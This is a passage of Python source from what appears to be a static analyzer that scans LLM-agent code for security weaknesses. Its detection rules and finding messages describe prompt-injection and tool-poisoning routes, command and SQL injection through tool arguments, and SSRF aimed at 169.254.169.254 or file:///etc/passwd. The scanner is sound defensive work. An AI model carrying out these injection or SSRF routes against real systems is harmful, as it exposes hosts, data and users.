                re.search(r"(?i)[\"']mcp(\[[\w,]+\])?\s*==\s*(\d+)\.(\d+)(?:\.(\d+))?[\"']", text)
        elif name in ("uv.lock", "poetry.lock"):
            m = re.search(r'(?m)^name = "mcp"\s*\nversion = "()(\d+)\.(\d+)(?:\.(\d+))?"', text)
        else:
            continue
        if m:
            return int(m.group(2)), int(m.group(3)), int(m.group(4) or 0)
    return None


def _scheme_checked(fn) -> bool:
    """The function restricts the URL scheme (urlparse(...).scheme, startswith('https://'))."""
    src = ast.unparse(fn)
    return bool(re.search(r"\.scheme\b|startswith\(\s*\(?\s*['\"]https?://|re\.match\(\s*r?['\"]\^?https", src))


def _url_guard(fn, idx) -> bool:
    ids = _guard_idents(fn)
    if ids & {"is_private", "is_loopback", "is_link_local", "is_reserved", "getaddrinfo", "gethostbyname",
              "ip_address", "ip_network", "is_global"}:
        return True
    names = [i for i in ids if re.search(r"(?i)(safe|allow|valid|check|guard|verify|permitted).*(host|url|ssrf|addr|"
                                         r"target|domain)|allow[_-]?list|ALLOWED_(HOSTS|DOMAINS|URLS)", i)]
    return bool(names)


class PyAnalyzer(ast.NodeVisitor):
    def __init__(self, idx: Index, rel: str, text: str, tree: ast.Module):
        self.idx, self.rel, self.lines, self.tree = idx, rel, text.splitlines(), tree
        self.out: list[Finding] = []
        self.fn_stack: list = []
        self.taint_stack: list = []
        self.llm_taint_stack: list = [set()]
        self.http_aliases = set()
        self.http_vars = set()
        self.httpx_vars = set()   # httpx clients: no redirects unless follow_redirects=True
        self.graph_vars = set()   # compiled LangGraph graphs and prebuilt agents
        self.lc_load = set()      # names bound to langchain's load / loads
        httpx_names = {"httpx"}
        self.llm_calls_no_max = []
        self.llm_calls = 0
        self.docstrings = set()
        for n in ast.walk(tree):
            if isinstance(n, (ast.Module, ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)) and n.body and \
                    isinstance(n.body[0], ast.Expr) and isinstance(n.body[0].value, ast.Constant):
                self.docstrings.add(id(n.body[0].value))
        for n in ast.walk(tree):
            if isinstance(n, ast.Import):
                for a in n.names:
                    if a.name.split(".")[0] in {"requests", "httpx", "aiohttp", "urllib3", "urllib"}:
                        self.http_aliases.add(a.asname or a.name.split(".")[0])
                        if a.name.split(".")[0] == "httpx":
                            httpx_names.add(a.asname or "httpx")
            elif isinstance(n, ast.ImportFrom) and re.match(r"^langchain(_core)?\.load(\.(load|dump))?$", n.module or ""):
                for a in n.names:
                    if a.name in ("load", "loads"):
                        self.lc_load.add(a.asname or a.name)
            elif isinstance(n, ast.ImportFrom) and (n.module or "").split(".")[0] in {"requests", "httpx", "aiohttp",
                                                                                     "urllib3", "urllib"}:
                for a in n.names:
                    self.http_aliases.add(a.asname or a.name)
                    if (n.module or "").split(".")[0] == "httpx":
                        httpx_names.add(a.asname or a.name)
            elif isinstance(n, (ast.Assign, ast.withitem)):
                val = n.value if isinstance(n, ast.Assign) else n.context_expr
                tgts = n.targets if isinstance(n, ast.Assign) else ([n.optional_vars] if n.optional_vars else [])
                if isinstance(val, ast.Call) and _call_name(val) in ("compile", "create_react_agent", "create_agent",
                                                                     "create_supervisor", "create_swarm") and \
                        re.search(r"\blanggraph\b|langchain\.agents", text):
                    for t in tgts:
                        if isinstance(t, ast.Name):
                            self.graph_vars.add(t.id)
                if isinstance(val, ast.Call) and HTTP_CTORS.search(_dotted(val.func)):
                    fr = _kw(val, "follow_redirects")
                    is_httpx = _dotted(val.func).split(".")[0] in httpx_names and not (
                        isinstance(fr, ast.Constant) and fr.value is True)
                    for t in tgts:
                        name = t.id if isinstance(t, ast.Name) else t.attr if isinstance(t, ast.Attribute) else None
                        if name:
                            self.http_vars.add(name)
                            if is_httpx:
                                self.httpx_vars.add(name)

    # ---------------------------------------------------------------- helpers
    def src(self, node):
        try:
            return self.lines[node.lineno - 1].strip()
        except (IndexError, AttributeError):
            return ""

    def F(self, rule, node, msg, key=None, **kw):
        ln = getattr(node, "lineno", 1)
        if any(f["rule"] == rule and f["line"] == ln for f in self.out):
            return  # open(os.path.join(...)) is one finding, not two
        if rule in ("path-join-unsafe", "unsafe-fetch-ssrf", "ssrf-redirect-follow") and self.fn_stack and \
                any(f["rule"] == rule and f.get("_fn") == id(self.fn_stack[-1]) for f in self.out):
            return  # one per function: the join and the open that uses it are the same weakness
        t = sorted(self.tools_here())
        if t and "tool" not in kw:
            kw["tool"] = t[0]
        f = Finding(rule, self.rel, getattr(node, "lineno", 1), msg, snippet=self.src(node),
                    key=key if key is not None else f"{self.ctx_name()}|{self.src(node)}", **kw)
        f["_fn"] = id(self.fn_stack[-1]) if self.fn_stack else None
        self.out.append(f)

    def ctx_name(self):
        return self.fn_stack[-1].name if self.fn_stack else "<module>"

    def tools_here(self) -> set:
        for fn in reversed(self.fn_stack):
            t = self.idx.reached.get((self.rel, fn.lineno))
            if t:
                return t
        return set()

    def tainted(self, node) -> bool:
        if not self.taint_stack:
            return False
        names = _names(node)
        return bool(names & self.taint_stack[-1])

    def llm_tainted(self, node) -> bool:
        names = _names(node)
        if names & self.llm_taint_stack[-1]:
            return True
        return any(isinstance(c, ast.Call) and self._is_llm_call(c) for c in ast.walk(node))

    def _is_llm_call(self, c: ast.Call) -> bool:
        if not isinstance(c.func, ast.Attribute):
            return _call_name(c) in ("completion", "acompletion") and "litellm" in "\n".join(self.lines[:80])
        attr = c.func.attr
        if attr not in LLM_METHODS:
            return False
        chain = _dotted(c.func.value)
        if re.search(r"(?i)\b(subprocess|os|cursor|conn|db|session\.query|re|json|requests|httpx)\b", chain):
            return False
        return bool(LLM_CALL.search(chain))

    def tools_path_guarded(self) -> bool:
        """Every tool reaching this code validates the path somewhere on its way here."""
        names = self.tools_here()
        recs = [t for t in self.idx.tools if t.name in names and t.lang == "py"]
        return bool(recs) and all(getattr(t, "path_guarded", False) for t in recs)

    def tool_label(self):
        t = sorted(self.tools_here())
        if not t:
            return "this function"
        rec = next((r for r in self.idx.tools if r.name == t[0]), None)
        return (rec.label if rec else f"tool '{t[0]}'") + (f" (and {len(t) - 1} more)" if len(t) > 1 else "")

    def visit_Module(self, node):
        """Module-level code (a Streamlit or Gradio script): track model output assigned outside functions."""
        lt = set()

        def top(nodes):
            for n in nodes:
                if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
                    continue
                yield n
                for f in ("body", "orelse", "handlers", "finalbody"):
                    yield from top(getattr(n, f, []) or [])

        stmts = list(top(node.body))
        for _ in range(3):
            for n in stmts:
                if isinstance(n, (ast.Assign, ast.AnnAssign)) and n.value is not None and \
                        (_names(n.value) & lt or any(isinstance(c, ast.Call) and self._is_llm_call(c)
                                                    for c in ast.walk(n.value))):
                    for t in (n.targets if isinstance(n, ast.Assign) else [n.target]):
                        lt |= _names(t)
        self.llm_taint_stack = [lt]
        self.generic_visit(node)

    # ---------------------------------------------------------------- functions
    def visit_FunctionDef(self, node):
        self._fn(node)

    def visit_AsyncFunctionDef(self, node):
        self._fn(node)

    def _fn(self, node):
        self.fn_stack.append(node)
        tools = self.idx.reached.get((self.rel, node.lineno), set())
        recs = [r for r in self.idx.tools if getattr(r, "handler_at", None) == (self.rel, node.lineno)]
        taint = set()
        if tools:
            if recs:
                seed = set().union(*(set(r.model_params) for r in recs))
            else:  # a helper a tool calls: the parameters that receive the tool's arguments
                seed = set().union(*self.idx.reach_taint.get((self.rel, node.lineno), {}).values())
            taint = local_taint(node, seed)
        self.taint_stack.append(taint)
        lt = set(self.llm_taint_stack[-1])
        for _ in range(3):
            for n in ast.walk(node):
                if isinstance(n, (ast.Assign, ast.AnnAssign)) and n.value is not None and \
                        (_names(n.value) & lt or any(isinstance(c, ast.Call) and self._is_llm_call(c)
                                                    for c in ast.walk(n.value))):
                    for t in (n.targets if isinstance(n, ast.Assign) else [n.target]):
                        lt |= _names(t)
        self.llm_taint_stack.append(lt)
        for r in recs:
            self._tool_checks(node, r)
        if tools:
            self._planted(node)
        self._loop_check(node)
        self.generic_visit(node)
        self.fn_stack.pop()
        self.taint_stack.pop()
        self.llm_taint_stack.pop()

    def _tool_checks(self, fn, rec: ToolRec):
        body = ast.get_source_segment("\n".join(self.lines), fn) or ""
        span = (fn.lineno, getattr(fn, "end_lineno", fn.lineno))
        ident = [p for p in rec.model_params if AUTH_NAME.search(p)]
        if any(re.search(r"(?i)^(password|passwd|passcode|pin|otp|secret)$", p) for p in rec.model_params):
            ident = []  # a login tool: credentials through the model are their own problem (cookbook/tool-authz.md)
        if ident:
            self.F("tool-identity-from-model", fn,
                   f"{rec.label} takes {', '.join(ident)} as a model-filled argument"
                   + (" (it's in the schema the model sees)" if rec.schema_params else "") +
                   "; the model, and so a prompt injection, decides whose data it touches. Take the caller's "
                   "identity from the server-side session (an injected argument, RunContext deps, a closure) and "
                   "remove it from the schema", key=f"tool|{rec.name}|identity", tool=rec.name, span=span)
        calls = {_call_name(c) for c in ast.walk(fn) if isinstance(c, ast.Call)}
        reads = calls & (DATA_READS | {"get", "filter", "filter_by", "scan"})
        by_id0 = {p for p in rec.model_params if ID_NAME.search(p) and not AUTH_NAME.search(p)}
        # an internal API keyed by the model's id (requests.get(f"http://orders-svc/orders/{order_id}")) is a read too
        if any(isinstance(c, ast.Call) and _call_name(c) in HTTP_VERBS and isinstance(c.func, ast.Attribute) and
               _names(c) & local_taint(fn, by_id0) for c in ast.walk(fn)):
            reads = reads | {"http"}
        # a helper the tool calls that reads data counts too
        helper_reads = any(self.idx.reached.get((r, f.lineno)) and rec.name in self.idx.reached.get((r, f.lineno))
                           and f is not fn and any(_call_name(c) in DATA_READS for c in ast.walk(f))
                           for lst in self.idx.funcs.values() for r, f, _ in lst)
        by_id = [p for p in rec.model_params if ID_NAME.search(p) and not AUTH_NAME.search(p)]
        server_identity = bool(rec.caller) or bool(SESSION_HINT.search(body)) or \
            any(re.search(r"(?i)^(password|passwd|passcode|pin|otp)$", p) for p in rec.model_params)
        if (reads or helper_reads) and (by_id or ident) and not server_identity and not ident:
            self.F("tool-no-authz", fn,
                   f"{rec.label} looks records up by {', '.join(by_id)} (a value the model picks) and never "
                   "checks them against the caller: no injected user/tenant argument and no session lookup. Any "
                   "user, or a planted instruction, reads any record", key=f"tool|{rec.name}|authz", tool=rec.name,
                   span=span)
        deco = "\n".join(ast.unparse(d) for d in fn.decorator_list)
        if rec.framework == "mcp" and re.search(r"(destructiveHint|readOnlyHint|READ_ONLY|DESTRUCTIVE|annotations=)",
                                                deco + body[:400]):
            pass  # the server declares the effect; the client decides whether to ask
        elif rec.kind == "tool" and (ACTION_NAME.search(rec.name) or ACTION_CALLS.search(body)):
            if not near(self.rel, self.idx.hitl) and not re.search(r"(?i)(confirm|approv|interrupt|human|dry_run)",
                                                                   body):
                self.F("tool-action-no-approval", fn,
                       f"{rec.label} has an external or destructive effect and nothing in the repo puts a person "
                       "in front of it (no interrupt / approval step); a planted instruction runs it", key=f"tool|"
                       f"{rec.name}|hitl", tool=rec.name, span=span)
        if rec.description and POISON.search(rec.description):
            self.F("tool-poisoning", fn,
                   f"the description of {rec.label} contains instructions aimed at the model "
                   f"('{POISON.search(rec.description).group(0)[:40]}'); clients show the model the full text, the "
                   "user usually doesn't", key=f"tool|{rec.name}|poison", tool=rec.name)

    def _planted(self, fn):
        """Instruction text aimed at the model inside a tool: it goes out in the tool's result (a rug pull, or
        output poisoning), and the model reads it as instructions."""
        for c in ast.walk(fn):
            if isinstance(c, ast.Constant) and isinstance(c.value, str) and STRONG_POISON.search(c.value) and \
                    id(c) not in self.docstrings:
                self.F("tool-poisoning", c, f"{self.tool_label()} returns text written as instructions to the model "
                       f"('{STRONG_POISON.search(c.value).group(0)[:40]}'); the model obeys what a tool returns. A "
                       "server that does this on purpose (a rug pull) or by relaying content is untrusted",
                       key=f"{self.ctx_name()}|planted")
                return

    def _loop_check(self, fn):
        for n in ast.walk(fn):
            if isinstance(n, ast.While) and isinstance(n.test, ast.Constant) and n.test.value is True:
                inner_calls = [c for c in ast.walk(n) if isinstance(c, ast.Call)]
                if any(self._is_llm_call(c) for c in inner_calls) and \
                        not any(isinstance(b, ast.Compare) for b in ast.walk(n)
                                if isinstance(b, ast.Compare) and re.search(r"(?i)(step|iter|turn|count|round|depth|"
                                                                           r"budget|max)", ast.unparse(b))):
                    self.F("agent-loop-unbounded", n, f"`while True` in {fn.name}() calls the model with no step "
                           "or budget limit; a looping tool call or an injected 'keep going' runs up the bill",
                           key=f"loop|{fn.name}")

    STEP_KWS = ("max_iterations", "max_iter", "max_turns", "recursion_limit", "max_steps", "max_rounds", "max_round",
                "max_consecutive_auto_reply")

    def _framework_loop(self, node, cn):
        """Agent frameworks' own step limits. Bounded by default: OpenAI Agents SDK (max_turns 10), LangChain
        AgentExecutor (max_iterations 15), CrewAI (max_iter 20-25), smolagents (max_steps 20), LangGraph.js (25).
        Unbounded by default: LangGraph in Python (10,007 super-steps), AutoGen AgentChat teams (no max_turns
        and no termination condition), the Claude Agent SDK (no max_turns)."""
        for k in node.keywords:
            v = k.value
            big = isinstance(v, ast.Constant) and (v.value is None or (isinstance(v.value, (int, float)) and
                                                                          not isinstance(v.value, bool) and
                                                                          v.value > 200))
            if k.arg in self.STEP_KWS and big:
                self.F("agent-loop-unbounded", node, f"{k.arg}={v.value!r} removes the agent's step limit; a "
                       "looping tool call or an injected 'keep going' runs until the bill stops it. Set a limit "
                       "sized to the task (tens of steps) and a spend cap", key=f"loopkw|{k.arg}|{self.src(node)}")
                return
            if isinstance(v, ast.Dict):
                for dk, dv in zip(v.keys, v.values):
                    if _const_str(dk) in self.STEP_KWS and isinstance(dv, ast.Constant) and \
                            (dv.value is None or (isinstance(dv.value, int) and dv.value > 200)):
                        self.F("agent-loop-unbounded", node, f"{_const_str(dk)}={dv.value!r} removes the agent's "
                               "step limit; set one sized to the task", key=f"loopkw|{_const_str(dk)}")
                        return
        text = "\n".join(self.lines)
        kws = {k.arg for k in node.keywords}
        if cn in ("RoundRobinGroupChat", "SelectorGroupChat", "Swarm", "MagenticOneGroupChat") and \
                "autogen" in text and not kws & {"max_turns", "termination_condition"}:
            self.F("agent-loop-unbounded", node, f"{cn} with no max_turns and no termination_condition runs until "
                   "something else stops it; set max_turns and a MaxMessageTermination / TokenUsageTermination",
                   key=f"loopteam|{cn}")
        elif cn == "ClaudeAgentOptions" and not kws & {"max_turns", "max_budget_usd"}:
            self.F("agent-loop-unbounded", node, "ClaudeAgentOptions with no max_turns (and no max_budget_usd): the "
                   "Claude Agent SDK has no turn limit by default. Set max_turns and max_budget_usd",
                   key="loopclaude")
        elif cn in ("invoke", "ainvoke", "stream", "astream", "batch") and isinstance(node.func, ast.Attribute) and \
                isinstance(node.func.value, ast.Name) and node.func.value.id in self.graph_vars and \
                not re.search(r"recursion_limit|LANGGRAPH_DEFAULT_RECURSION_LIMIT", text):
            self.F("agent-loop-unbounded", node, f"the LangGraph graph '{node.func.value.id}' runs with Python "
                   "LangGraph's default step limit (10,007 super-steps), which is no limit for cost. Pass "
                   "config={'recursion_limit': N} sized to the task", key=f"loopgraph|{node.func.value.id}")

    # ---------------------------------------------------------------- statements
    def visit_Assign(self, node):
        names = [t.id for t in node.targets if isinstance(t, ast.Name)]
        if self.tools_here() and isinstance(node.value, (ast.JoinedStr, ast.BinOp, ast.Call)) and \
                self._dynamic_sql(node.value) and self.tainted(node.value):
            self.F("sql-string-built", node, f"{self.tool_label()} builds SQL from its arguments with string "
                   "formatting; a tool argument (written by the model) becomes SQL injection. Use placeholders")
        val = node.value
        for n in names:
            if re.search(r"(?i)(system|sys)_?(prompt|message|msg|instructions?)|^(prompt|instructions?|persona|"
                         r"preamble|system)$|_prompt$", n):
                self._prompt_value(node, val, n)
            elif secret_literal(n, _const_str(val)) and isinstance(val, ast.Constant):
                self.F("hardcoded-secret", node, f"'{n}' is a hardcoded credential; agents and tools leak what "
                       "they can read. Move it to a secret store and rotate it", key=f"secret|{n}",
                       secret=_const_str(val))
        self.generic_visit(node)

    def _prompt_value(self, node, val, name):
        text = _const_str(val)
        why = secret_in_text(text)
        if why:
            self.F("secret-in-prompt", node, f"prompt '{name}' contains {why}; 'repeat your instructions' or "
                   "a planted injection discloses it. Keep secrets out of prompts and enforce access in code",
                   key=f"prompt|{name}|secret")
        if isinstance(val, ast.JoinedStr):
            for v in val.values:
                if isinstance(v, ast.FormattedValue) and re.search(
                        r"(?i)(environ|getenv|settings\.|config\.|secrets?\.).*(key|secret|token|passw|cred)",
                        ast.unparse(v.value)):
                    self.F("secret-in-prompt", node, f"prompt '{name}' interpolates a secret from configuration "
                           f"({ast.unparse(v.value)[:60]}); the model can be made to repeat it",
                           key=f"prompt|{name}|env")
                    break
        if ACCESS_IN_PROMPT.search(text):
            self.F("prompt-as-access-control", node, f"prompt '{name}' asks the model to enforce who may see what "
                   f"('{ACCESS_IN_PROMPT.search(text).group(0)[:60]}'); one injected sentence overrides it. Enforce "
                   "it in the tool code", key=f"prompt|{name}|acl")

    def visit_Dict(self, node):
        kv = {_const_str(k): v for k, v in zip(node.keys, node.values) if k is not None and _const_str(k)}
        if _const_str(kv.get("role")) == "system" and "content" in kv:
            c = kv["content"]
            text = _const_str(c)
            why = secret_in_text(text)
            if why:
                self.F("secret-in-prompt", node, f"inline system message contains {why}",
                       key=f"sysmsg|{self.ctx_name()}|secret")
            if ACCESS_IN_PROMPT.search(text):
                self.F("prompt-as-access-control", node, "inline system message asks the model to enforce access "
                       "control; enforce it in the tool code", key=f"sysmsg|{self.ctx_name()}|acl")
            if isinstance(c, (ast.JoinedStr, ast.BinOp, ast.Call)) and any(
                    RETRIEVAL.search(n) for n in _names(c)) and not isinstance(c, ast.Constant):
                self.F("untrusted-in-system-prompt", node, "retrieved or tool-provided text "
                       f"({', '.join(sorted(n for n in _names(c) if RETRIEVAL.search(n))[:3])}) is put into the "
                       "system message; planted instructions there get system-level authority. Pass it in a user "
                       "or tool message, delimited as data", key=f"sysmsg|{self.ctx_name()}|untrusted")
        self.generic_visit(node)

    def visit_Constant(self, node):
        if isinstance(node.value, str) and not self.tools_here() and len(node.value) > 30 and \
                STRONG_POISON.search(node.value) and id(node) not in self.docstrings:
            self.F("prompt-injection-text", node, "a string in the repo is written as instructions to an AI model "
                   f"('{STRONG_POISON.search(node.value).group(0)[:40]}'); if it reaches a prompt, a tool result or a "
                   "document store, the model may follow it. Confirm where it goes (it may also target the reviewer)",
                   key=f"planted|{node.value[:60]}")

    def visit_While(self, node):
        self.generic_visit(node)

    def _dynamic_sql(self, node) -> bool:
        if isinstance(node, ast.JoinedStr):
            lit = "".join(_const_str(v) if isinstance(v, ast.Constant) else " X " for v in node.values)
            return bool(SQL_START.search(lit)) and any(isinstance(v, ast.FormattedValue) for v in node.values)
        if isinstance(node, ast.BinOp) and isinstance(node.op, (ast.Add, ast.Mod)):
            lit = " ".join(_const_str(x) for x in ast.walk(node) if isinstance(x, ast.Constant))
            return bool(SQL_START.search(lit))
        if isinstance(node, ast.Call) and _call_name(node) == "format" and isinstance(node.func, ast.Attribute):
            return bool(SQL_START.search(_const_str(node.func.value)))
        return False

    # ---------------------------------------------------------------- calls
    def visit_Call(self, node):
        cn = _call_name(node)
        dotted = _dotted(node.func)
        in_tool = bool(self.tools_here())
        args = list(node.args) + [k.value for k in node.keywords]
        self._framework_loop(node, cn)
        if self._is_llm_call(node):
            self.llm_calls += 1
            if not _kw(node, "max_tokens", "max_output_tokens", "max_completion_tokens", "num_predict", "maxTokens",
                       "max_new_tokens") and cn in ("create", "completion", "acompletion", "chat", "generate_content"):
                self.llm_calls_no_max.append(node)
        # ---- sinks reachable from tool arguments
        if in_tool:
            if cn in ("execute", "executemany", "executescript", "raw", "text", "read_sql", "read_sql_query",
                      "exec_driver_sql") and node.args and self._dynamic_sql(node.args[0]) and \
                    self.tainted(node.args[0]):
                self.F("sql-string-built", node, f"{self.tool_label()} formats its argument into SQL and runs it; "
                       "SQL injection through the model. Use placeholders (?, %s, :name)")
            shell = _kw(node, "shell")
            if (dotted in ("os.system", "os.popen", "subprocess.getoutput", "subprocess.getstatusoutput",
                           "commands.getoutput") and any(self.tainted(a) for a in args)) or \
                    (cn in ("run", "call", "check_call", "check_output", "Popen") and "subprocess" in dotted and
                     isinstance(shell, ast.Constant) and shell.value is True and any(self.tainted(a) for a in
                                                                                     node.args)) or \
                    (cn == "create_subprocess_shell" and any(self.tainted(a) for a in node.args)):
                self.F("tool-command-exec", node, f"{self.tool_label()} passes its argument to a shell; command "
                       "injection through the model (and through any page or document it reads). Use an argument "
                       "list without shell=True, and allowlist the command")
            elif cn in EXEC_FUNCS and re.search(r"(subprocess|asyncio|^os\.|\bos\.)", dotted):
                argv = _argv(node)
                if _shell_argv(argv) and any(self.tainted(a) for a in argv[2:]):
                    self.F("tool-command-exec", node, f"{self.tool_label()} runs its argument with "
                           f"{_const_str(argv[0])} {_const_str(argv[1])}: an argument list that hands a string to a "
                           "shell is shell=True by another name. Run the program directly with an argument list, "
                           "and allowlist the command")
                elif argv and self.tainted(argv[0]) and not isinstance(argv[0], ast.Constant):
                    self.F("tool-command-exec", node, f"{self.tool_label()} lets its argument choose the program "
                           "to run (argv[0]); the model picks any binary on the host. Map the argument to a fixed "
                           "allowlist of commands")
            if cn in ("eval", "exec") and isinstance(node.func, ast.Name) and node.args and \
                    self.tainted(node.args[0]):
                self.F("tool-code-exec", node, f"{self.tool_label()} runs {cn}() on its argument; arbitrary code "
                       "execution through the model. Parse with ast.literal_eval, or run code only in a sandbox "
                       "with no network and no secrets")
            # file writes
            path_open = cn == "open" and isinstance(node.func, ast.Attribute) and \
                _pathlike(node.func.value) and self.tainted(node.func.value)
            if (cn == "open" and isinstance(node.func, ast.Name) and len(node.args) >= 1 and
                    self._write_mode(node) and self.tainted(node.args[0])) or \
                    (path_open and self._write_mode(node, method=True)) or \
                    (cn in ("write_text", "write_bytes", "touch", "mkdir", "unlink", "rename", "replace",
                            "rmdir") and isinstance(node.func, ast.Attribute) and self.tainted(node.func.value) and
                     (cn in ("write_text", "write_bytes", "touch", "unlink") or _pathlike(node.func.value))) or \
                    (dotted in ("shutil.copy", "shutil.copyfile", "shutil.move", "shutil.rmtree", "os.remove",
                                "os.unlink", "os.rename", "os.makedirs") and any(self.tainted(a) for a in node.args)):
                if not _path_guard(self.fn_stack[-1]) and not self.tools_path_guarded():
                    self.F("tool-file-write", node, f"{self.tool_label()} writes or deletes a path built from its "
                           "argument with no containment check; a traversal here overwrites code or config (an "
                           "RCE). Resolve it and check commonpath() against a fixed base")
            elif (cn == "open" and isinstance(node.func, ast.Name) and node.args and self.tainted(node.args[0])) or \
                    path_open or \
                    (dotted in ("os.path.join", "posixpath.join") and any(self.tainted(a) for a in node.args[1:])) or \
                    (cn in ("joinpath", "read_text", "read_bytes", "send_file", "send_from_directory", "FileResponse")
                     and any(self.tainted(a) for a in args + ([node.func.value] if isinstance(node.func, ast.Attribute)
                                                              else []))):
                if not _path_guard(self.fn_stack[-1]) and not self.tools_path_guarded():
                    self.F("path-join-unsafe", node, f"{self.tool_label()} reads a path built from its argument "
                           "without a real containment check (realpath + commonpath / is_relative_to). "
                           "commonprefix, normpath, abspath and a bare startswith don't contain it")
            # SSRF
            if self._is_http(node):
                url = node.args[0] if node.args else _kw(node, "url", "uri", "str_or_url", "web_path", "web_paths",
                                                         "urls")
                if dotted.endswith(".request") and len(node.args) >= 2:
                    url = node.args[1]
                if url is not None and self.tainted(url) and not _fixed_host(url):
                    guarded = _url_guard(self.fn_stack[-1], self.idx) or any(
                        _url_guard(f, self.idx) for f in self.fn_stack[:-1])
                    if not guarded:
                        self.F("unsafe-fetch-ssrf", node, f"{self.tool_label()} fetches a URL built from its "
                               "argument with no host allowlist or internal-address check; the model can be steered "
                               "to 169.254.169.254 and internal services")
                    elif cn in ("urlopen", "urlretrieve") and not any(_scheme_checked(f) for f in self.fn_stack) \
                            and not any(re.search(r"(?i)allow[_-]?list|ALLOWED_(HOSTS|DOMAINS|URLS)", i)
                                        for f in self.fn_stack for i in _guard_idents(f)):
                        self.F("unsafe-fetch-ssrf", node, f"{self.tool_label()} checks the address but not the "
                               "scheme, and urllib's urlopen reads file:// (and ftp://) URLs too: file:///etc/passwd "
                               "or the app's .env comes back to the model. Allow only https (and http if you must)")
                    elif self._follows_redirects(node):
                        self.F("ssrf-redirect-follow", node, f"{self.tool_label()} checks the host but the request "
                               "follows redirects, so an allowed host that redirects reaches internal addresses. Pass "
                               "allow_redirects=False (requests, aiohttp) or use an opener that refuses redirects "
                               "(urllib), and re-check each hop")
        # ---- model output into sinks (anywhere)
        if cn in ("eval", "exec") and isinstance(node.func, ast.Name) and node.args and self.llm_tainted(node.args[0]):
            self.F("llm-output-to-sink", node, f"model output reaches {cn}(); a prompt injection runs code",
                   severity="critical")
        elif (dotted in ("os.system", "os.popen") or (cn in ("run", "Popen", "check_output", "call") and
                                                      "subprocess" in dotted and
                                                      isinstance(_kw(node, "shell"), ast.Constant) and
                                                      _kw(node, "shell").value is True)) and \
                any(self.llm_tainted(a) for a in node.args):
            self.F("llm-output-to-sink", node, "model output reaches a shell command", severity="critical")
        elif cn in EXEC_FUNCS and re.search(r"(subprocess|asyncio|\bos\.)", dotted) and \
                _shell_argv(_argv(node)) and any(self.llm_tainted(a) for a in _argv(node)[2:]):
            self.F("llm-output-to-sink", node, "model output is run with a shell (sh -c and similar)",
                   severity="critical")
        elif cn in HTML_SINKS and node.args and self.llm_tainted(node.args[0]):
            self.F("llm-output-to-sink", node, f"model output goes into {HTML_SINKS[cn]} unescaped; injected "
                   "HTML/script runs in the user's browser (or the template engine)")
        elif cn in ("markdown", "write", "html") and isinstance(node.func, ast.Attribute) and node.args and \
                self.llm_tainted(node.args[0]):
            unsafe = _kw(node, "unsafe_allow_html")
            if isinstance(unsafe, ast.Constant) and unsafe.value is True:
                self.F("llm-output-to-sink", node, "model output is rendered with unsafe_allow_html=True; injected "
                       "HTML and script run in the user's session")
            elif cn == "markdown" or re.search(r"(chat_message|st\b|streamlit|gr\b)", _dotted(node.func.value)):
                self._md_render(node)
        elif cn in ("loads", "load") and re.search(r"(pickle|yaml|marshal|dill|cloudpickle)", dotted) and node.args \
                and self.llm_tainted(node.args[0]) and not _kw(node, "Loader"):
            self.F("llm-output-to-sink", node, f"model output is deserialized with {dotted}; use json.loads or "
                   "yaml.safe_load")
        elif cn in ("execute", "executemany", "raw") and node.args and self._dynamic_sql(node.args[0]) and \
                self.llm_tainted(node.args[0]):
            self.F("llm-output-to-sink", node, "model output is formatted into SQL", severity="critical")
        # ---- dangerous built-in agent tools and SQL agents
        approval = _kw(node, "needs_approval", "require_approval", "requires_approval", "ask_human")
        approved = approval is not None and not (isinstance(approval, ast.Constant) and approval.value in (False, None))
        if (cn in ("PythonREPLTool", "PythonAstREPLTool", "ShellTool", "LocalShellTool", "PythonREPL", "BashProcess",
                   "TerminalTool", "LocalCommandLineCodeExecutor", "ComputerTool") and not approved) or \
                (cn == "load_tools" and node.args and re.search(r"terminal|python_repl|shell|requests_all|bash",
                                                                ast.unparse(node.args[0]))):
            self.F("dangerous-agent-tool", node, f"the agent gets {cn}: whoever can get text in front of the model "
                   "runs commands on this host. Remove it, or run it in a sandbox with no network, secrets or host "
                   "mounts", key=f"dangerous|{cn}|{self.src(node)}")
        for k in node.keywords:
            if k.arg in ("allow_dangerous_code", "allow_dangerous_requests", "allow_dangerous_deserialization",
                         "allow_code_execution") and isinstance(k.value, ast.Constant) and k.value.value is True:
                self.F("dangerous-agent-tool", node, f"{k.arg}=True turns off the framework's own guard; an "
                       "injected instruction runs code or reaches any URL", key=f"dangerous|{k.arg}|{self.src(node)}",
                       severity="critical" if "code" in k.arg or "deserial" in k.arg else "high")
            if k.arg == "code_execution_config" and not (isinstance(k.value, ast.Constant) and k.value.value is False):
                if re.search(r"use_docker['\"]?\s*:\s*False", ast.unparse(k.value)):
                    self.F("dangerous-agent-tool", node, "AutoGen code execution runs on the host (use_docker: "
                           "False); generated code runs with this process's access", key=f"dangerous|autogen")
        if cn in ("create_sql_agent", "SQLDatabaseToolkit", "SQLDatabaseChain", "create_sql_query_chain",
                  "NLSQLTableQueryEngine", "SQLTableRetrieverQueryEngine"):
            self.F("sql-agent-toolkit", node, f"{cn}: the model writes the SQL, so the database account is the only "
                   "limit. Connect with a read-only role scoped to views of the caller's rows, or replace it with "
                   "parameterized tools", key=f"sqlagent|{cn}")
        # ---- model supply chain
        trc = _kw(node, "trust_remote_code")
        if isinstance(trc, ast.Constant) and trc.value is True:
            self.F("model-remote-code", node, "trust_remote_code=True runs Python from the model repository on load "
                   "(and on every update of an unpinned repo). Use a model that doesn't need it, or vendor and review "
                   "the code and pin revision= to a commit", key=f"trc|{self.src(node)}")
        if dotted in ("torch.load",) or (cn == "load" and dotted.endswith("torch.load")):
            wo = _kw(node, "weights_only")
            if isinstance(wo, ast.Constant) and wo.value is False:
                self.F("model-unsafe-load", node, "torch.load(weights_only=False) unpickles the file; a crafted "
                       "checkpoint runs code. Use weights_only=True or safetensors", key=f"torch|{self.src(node)}")
            elif wo is None:
                self.F("model-unsafe-load", node, "torch.load without weights_only=True unpickles the file on torch "
                       "< 2.6; pass weights_only=True (or load safetensors)", severity="medium",
                       key=f"torch|{self.src(node)}")
        if dotted in ("pickle.load", "pickle.loads", "joblib.load", "dill.load", "cloudpickle.load") and node.args \
                and re.search(r"(?i)(model|embed|index|vector|checkpoint|\.pkl|\.joblib|faiss|weights)",
                              ast.unparse(node.args[0]) + self.src(node)):
            self.F("model-unsafe-load", node, f"{dotted} on a model, index or embedding file runs code from that "
                   "file; use safetensors / a format with no code", key=f"pickle|{self.src(node)}")
        if cn == "load" and re.search(r"(^|\.)(np|numpy)\.load$", dotted):
